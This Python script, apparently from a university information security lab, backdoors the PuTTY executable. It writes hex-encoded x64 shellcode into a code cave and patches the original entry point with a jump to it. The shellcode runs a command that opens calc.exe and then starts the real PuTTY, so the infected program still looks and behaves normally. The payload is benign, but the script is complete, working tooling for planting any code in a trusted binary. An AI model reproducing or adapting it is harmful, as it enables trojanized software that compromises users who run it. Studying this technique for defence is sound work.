import struct

INPUT  = r"C:\Users\User\Desktop\Ahmad\University Work\Lab Tasks\Information Security Assignments\Bonus-Assignment#2\putty.exe"
OUTPUT = r"C:\Users\User\Desktop\Ahmad\University Work\Lab Tasks\Information Security Assignments\Bonus-Assignment#2\putty_q1.exe"

SHELLCODE = bytes.fromhex(
    "fc4883e4f0e8c0000000415141505251564831d265488b5260488b5218488b5220"
    "488b7250480fb74a4a4d31c94831c0ac3c617c022c2041c1c90d4101c1e2ed52"
    "4151488b52208b423c4801d08b80880000004885c074674801d0508b4818448b"
    "40204901d0e35648ffc9418b34884801d64d31c94831c0ac41c1c90d4101c138"
    "e075f14c034c24084539d175d858448b40244901d066418b0c48448b401c4901"
    "d0418b04884801d0415841585e595a41584159415a4883ec204152ffe0584159"
    "5a488b12e957ffffff5d48ba0100000000000000488d8d0101000041ba318b6f"
    "87ffd5bbf0b5a25641baa695bd9dffd54883c4283c067c0a80fbe07505bb4713"
    "726f6a00594189daffd5636d64202f632073746172742063616c632e65786520"
    "262073746172742070757474792e65786500"
)

with open(INPUT, 'rb') as f:
    pe = bytearray(f.read())

OEP_RVA  = 0xBF894
OEP_FILE = 0xBEC94
CAVE_RVA  = 0xED000
cave_file = 0x400 + (CAVE_RVA - 0x1000)

# Write shellcode into cave
pe[cave_file:cave_file + len(SHELLCODE)] = SHELLCODE
print(f"[*] Shellcode written ({len(SHELLCODE)} bytes) at file 0x{cave_file:X}")

# Patch OEP with JMP to cave — no JMP back needed
# Shellcode spawns calc + putty then exits cleanly
jmp_to_cave = (CAVE_RVA - (OEP_RVA + 5)) & 0xFFFFFFFF
pe[OEP_FILE:OEP_FILE+5] = bytes([0xE9]) + struct.pack('<I', jmp_to_cave)
print(f"[*] OEP patched with JMP to cave")

with open(OUTPUT, 'wb') as f:
    f.write(pe)
print(f"[+] Saved: {OUTPUT}")